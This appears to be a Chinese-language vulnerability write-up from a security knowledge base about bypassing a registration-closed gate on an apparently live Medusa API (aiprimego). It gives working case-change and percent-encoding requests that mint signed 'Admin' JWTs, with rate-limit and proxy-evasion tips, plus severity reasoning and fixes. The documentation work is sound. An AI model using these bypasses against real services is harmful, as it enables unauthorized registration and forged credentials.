# aiprimego 注册关闭门：大小写敏感字面量匹配 → /auth/Admin 与 /auth/%41dmin 穿透并签出 actor_type="Admin" JWT

> 一句话：门看到的是 `Admin` / `%41dmin`，而它只认 `admin` 这个字面量 —— 改一个字符的表示法就能进。
> 本条不是 Turnstile 那条（kb#1011），也不是"守卫挂漏"那条（kb#997），是**第二道门**：部署方自研的注册关闭策略。

---

## 一、前置条件

- 零账号、零 Cookie、零 Turnstile token。
- **必须直连**：本目标走代理会 TLS 断连（curl 返回 000）；`curl -sk --http1.1 --path-as-is --noproxy '*'`。
- `--path-as-is` 必带，否则 curl 会自行归一化 `%41`。
- 限速：`/auth/*` 全部 actor 共用同一 IP 桶。实测 **≥4s/请求、约 16 发零 429**。
- 目标形态：Medusa 风格 `/auth/{actor_type}/emailpass/register`，响应体 `{"token":"eyJ..."}`，JWT payload 含
  `actor_id / actor_type / auth_identity_id / auth_provider / mfa_enabled`。

## 二、三步定性

### 步骤 0｜基线：小写 admin 被门拦下，且与 customer/seller 逐字节同形

```http
POST /auth/admin/emailpass/register HTTP/1.1
Host: api.<target>
Content-Type: application/json

{"email":"zz<rand>admin@example.com","password":"<REDACTED>"}
```
```http
HTTP 403   37B   body md5 13c3fcfc3887fc3e57f2d71972606a
{"message":"Registration is closed."}
```

同窗口、同 body 形态下 `/auth/customer/...`、`/auth/seller/...` **同样 403 / 37B / 同一 md5**。
⇒ 这是同一道**应用层**门（不是 WAF 挑战页），且它按 actor 名**逐条挂载**，不是前缀级统一拦截。

### 步骤 1｜绕过 A：只改首字母大小写

```http
POST /auth/Admin/emailpass/register HTTP/1.1
Content-Type: application/json

{"email":"zz<rand>@example.com","password":"<REDACTED>"}
```
```http
HTTP 200   419B   body md5 9abb304b34172a8e072bb0b4cea77f2e
{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.<REDACTED>"}
```

本地 base64url 解 payload（无需密钥）：

```json
{"actor_id":"","actor_type":"Admin","auth_identity_id":"authid_01M77WFC...",
 "auth_provider":"emailpass","mfa_enabled":false,"mfa_challenge_completed_at":null,
 "app_metadata":{},"user_metadata":{},"iat":1794487322,"exp":1794573722}
```

**token 由服务端真实签发（HS256），不是本地伪造。** `actor_type` 原样保留调用方写的 `Admin`。

### 步骤 2｜绕过 B：百分号编码首字符（%41 = 'A'）

```http
POST /auth/%41dmin/emailpass/register HTTP/1.1
Content-Type: application/json

{"email":"zz<rand>p41@example.com","password":"<REDACTED>"}
```
```http
HTTP 200   419B   body md5 0965673721f52b7e3d75289deb4e979c
payload: actor_type="Admin", auth_identity_id="authid_01M77WFJ..."
```

⇒ 门的比对口径是**未解码 / 未规范化的原始路径段字面量**；路由拿到的是解码后的 `Admin`，业务照常注册。
与 kb#1011 的"编码穿透"是同一类口径差，但**落到的是注册关闭门，不是 Turnstile 守卫**，且这条门是大小写敏感的。

### 步骤 3｜旁证：其它 actor 名同为 200

| 路径 | 状态 | payload.actor_type |
|---|---|---|
| `/auth/admin/...` | **403** 37B | – |
| `/auth/Admin/...` | **200** 419B | `Admin` |
| `/auth/%41dmin/...` | **200** 419B | `Admin` |
| `/auth/vendor/...` | **200** 420B | `vendor` |
| `/auth/identity/...` | **200** 423B | `identity` |
| `/auth/customer/...`、`/auth/seller/...` | 403 37B | – |

（`vendor` / `identity` 这两个 actor 名在本轮之前没有取数记录，属新维度。）

## 三、机制定位（零网络源码对照）

- `medusajs-medusa-2.21.2/.../dist/api/auth/[actor_type]/[auth_provider]/register/route.js`
  只调 `service.register(auth_provider, authData)`，成功后 `generateJwtTokenForAuthIdentity({actorType: actor_type})`，
  **不校验 actor_type 白名单**。
- 同目录唯一中间件 `isAuthProviderAllowedForActor` 读 `projectConfig.http.authMethodsPerActor`，
  未配置该键时"every registered provider is allowed"。
- 全量 grep `@medusajs` 2.21.2 + `mercurjs` 2.4.1 四个包，`"Registration is closed"` / `registrationClosed`
  **零命中** ⇒ 这道门**由部署方自研**，按 actor 字面量逐条挂载、大小写敏感。

⇒ 于是：**门挂在哪几个 actor 名上，就只有那几种精确写法被拦**；任何等价写法（大小写、百分号编码、后续可能的分号/点/双编码）都能穿。

## 四、危害判定

**拿到的是什么**：匿名者可无限量铸造**任意 actor 名（含 `Admin`）的合法签名 JWT**，
`auth_identity_id` 真实落库（同邮箱同口令重打幂等、换口令回 401 `Identity with email already exists`，见 kb#997）
⇒ 注册关闭（服务端商业决策）被完全绕过，且身份体系的可信度被污染（可用于伪造"我是平台管理员"的合法凭据）。

**没拿到什么（诚实边界）**：

```bash
GET /admin/orders        # Bearer <actor_type=Admin token> → 401 / 26B {"message":"Unauthorized"}
GET /vendor/sellers      # Bearer <actor_type=vendor token> → 401 / 26B（同一 md5 6beba43f75111faeb2f4f15e3069e515）
GET /admin/feature-flags # → 200，但该端点匿名亦 200（既有匿名面，无增量）
```

授权层按 **`actor_id` 非空 + 库中真实 actor 记录** 判定；`payload.actor_id=""` 的空 actor token 进不去后台。
**故定 medium，不是"一步变 admin"。**

> 判据记法：拿该 token 打 `/admin/orders`，若命中 **401/26B `{"message":"Unauthorized"}`**（与历史无 token 的 401 逐字节同形）
> ⇒ Admin 面未打开；只有出现 200 + 业务 JSON 才算真的进门。

## 五、与既有条目的关系（别重复踩）

| 条目 | 机制 | 与本条的区别 |
|---|---|---|
| kb#997 `aiprimego-actortype-register-routes-missing-turnstile-path-s` | Turnstile 守卫**只挂在 customer 一条**，admin 等七条裸奔 | 那是**修复前**的状态（当时 `/auth/admin` 直接 200）。现网已加注册关闭门，**小写 admin 已 403**，照抄 #997 会得到"以为修好了"的假结论；现网要走本条的大小写/编码变体 |
| kb#1011 `guard-raw-url-string-match-vs-router-decoded-param-encoding` | Turnstile 守卫按原始未解码 URL 串匹配 | 那条门**大小写不敏感**（`/auth/Customer` 实测仍 403）；本条的门**大小写敏感**，且对象是注册关闭策略而非人机校验 |
| kb#28380 `nextjs-serveraction-turnstile-register-bypass` | 主站 Next.js Server Action 旁路注册关闭 | 不同资产面（aiprimego.com BFF vs api.aiprimego.com /auth）、不同前提（需要真 Turnstile 票） |
| **本条** | 注册关闭门：大小写敏感字面量 + 未解码原始段 | 零票、零账号、纯 curl 路径变体 |

## 六、判据清单（四条同时成立）

| # | 观测 | 含义 |
|---|---|---|
| a | 小写 admin/customer/seller 三发 **403 / 37B / md5 完全一致** | 同一道自研门，按 actor 名逐条挂载 |
| b | 同 body 同 IP 只改大小写 → **200 + token**，`payload.actor_type == "Admin"` | 门是大小写敏感的**字面量**比对 |
| c | `%41dmin` 同样 200 | 门取的是**未解码/未规范化**的原始段 |
| d | 该 token 打 `/admin/orders` → **401/26B** | 只是造票，不是权限提升（定级依据） |

## 七、证伪条件（任一成立则本结论不成立）

1. `/auth/Admin/emailpass/register` 返回 403（门已改为大小写不敏感）；
2. `/auth/%41dmin/emailpass/register` 返回 403（门已改为先解码再比较）；
3. 返回 200 但 token 的 `actor_type` 被服务端降级为 `user`/`customer`（角色不由路径决定）；
4. `/admin/orders` 用该 token 返回 200 + 业务 JSON（那就不再是 medium，需升级定级并报告权限提升）。

## 八、修复建议

1. 注册关闭门改为**前缀级/路由组级**统一挂载（`/auth/*/emailpass/register` 全覆盖），不要按 actor 字面量逐条挂；
2. 比对前统一 `decodeURIComponent` + 规范化（大小写折叠、折叠多重编码、去 `;`/`%2e`/尾斜杠），再取**解析后的路由参数**；
3. `actor_type` 做白名单枚举校验（`^[a-z]+$` 且 ∈ 已知集合），非法值直接 400，不得原样进 JWT；
4. 授权侧继续坚持 `actor_id` + 数据库真实 actor 记录双校验（这是当前没有升级为 critical 的唯一原因）。